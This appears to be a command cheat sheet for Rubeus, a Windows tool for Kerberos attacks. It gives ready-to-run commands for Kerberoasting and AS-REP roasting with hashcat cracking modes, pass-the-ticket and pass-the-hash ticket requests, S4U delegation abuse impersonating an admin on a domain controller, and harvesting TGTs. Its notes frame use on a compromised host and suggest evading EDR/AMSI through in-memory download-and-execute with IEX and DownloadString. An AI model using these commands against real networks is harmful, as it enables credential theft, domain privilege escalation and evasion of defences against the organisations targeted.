# Introduction
+ Rubeus is a C# toolset for raw Kerberos interaction and abuse on Windows — the "every Kerberos trick in one binary" utility.
+ Requests / renews tickets, does Kerberoasting, AS-REP roasting, pass-the-ticket, ticket forging, and delegation attacks.
+ Runs entirely on a Windows target (handy to push over a session and execute via PowerShell or in-memory loading).

# Commands
1. **List current tickets in memory (klist-style, but richer):**
```bash
$ Rubeus.exe klist
```

2. **Kerberoast — request TGS for every SPN account and crack offline:**
```bash
$ Rubeus.exe kerberoast /outfile:hashes.txt /nowrap
$ Rubeus.exe kerberoast /spn:MSSQLSvc/sql.corp.local:1433 /hashcatformat /outfile:spn.hash
```
+ `/nowrap` prints the hash on one line for easy copy; `/user:X` roasts only that account.

3. **AS-REP Roast — accounts with "does not require preauth":**
```bash
$ Rubeus.exe asreproast /format:hashcat /nowrap
```

4. **Request a TGS for a specific SPN with `/ptt` to inject it straight into the current session:**
```bash
$ Rubeus.exe asktgs /ticket:<base64-TGT> /spn:CIFS/dc01.corp.local /ptt
```

5. **Pass-the-ticket / pass-the-key:**
```bash
$ Rubeus.exe ptt /ticket:<base64-kirbi>
$ Rubeus.exe asktgt /user:admin /rc4:<NT-hash> /ptt
```

6. **S4U and delegation abuse (constrained / RBCD):**
```bash
$ Rubeus.exe s4u /user:machine$ /rc4:<key> /impersonateuser:admin /msdsspn:CIFS/dc01 /ptt
```

7. **Monitor and harvest TGTs (e.g. for unconstrained delegation):**
```bash
$ Rubeus.exe monitor /interval:10 /filteruser:DC01$
```

## Options
+ */outfile*   : write the requests / hashes to a file.
+ */nowrap*    : print base64 tickets / hashes on a single line (great for copy-paste).
+ */ptt*       : "PassTheTicket" — load the ticket directly into the current logon session.
+ */rc4 /aes*  : pass-the-hash style ticket request using an NT hash or AES key.
+ */impersonateuser* : S4U2Self impersonation for delegation attacks.
+ */monitor*   : background watcher that grabs TGTs as they arrive.

## Notes
+ It is a dotnet tool for Windows; compile from github.com/GhostPack/Rubeus or grab a prebuilt release.
+ On Kali/Arch there is nothing to apt/yay — load the .exe on a compromised Windows box, or use the linux-side alternatives (impacket / nxc).
+ Kerberoast/ASREP output feeds straight into `hashcat -m 13100` / `-m 18200`.
+ `Rubeus.exe createnetonly` can embed tickets in a new "silent" logon session to avoid overwriting your own.
+ Watch for EDR / AMSI — in-memory invocation (`IEX(New-Object Net.WebClient).DownloadString(...)`) is common.
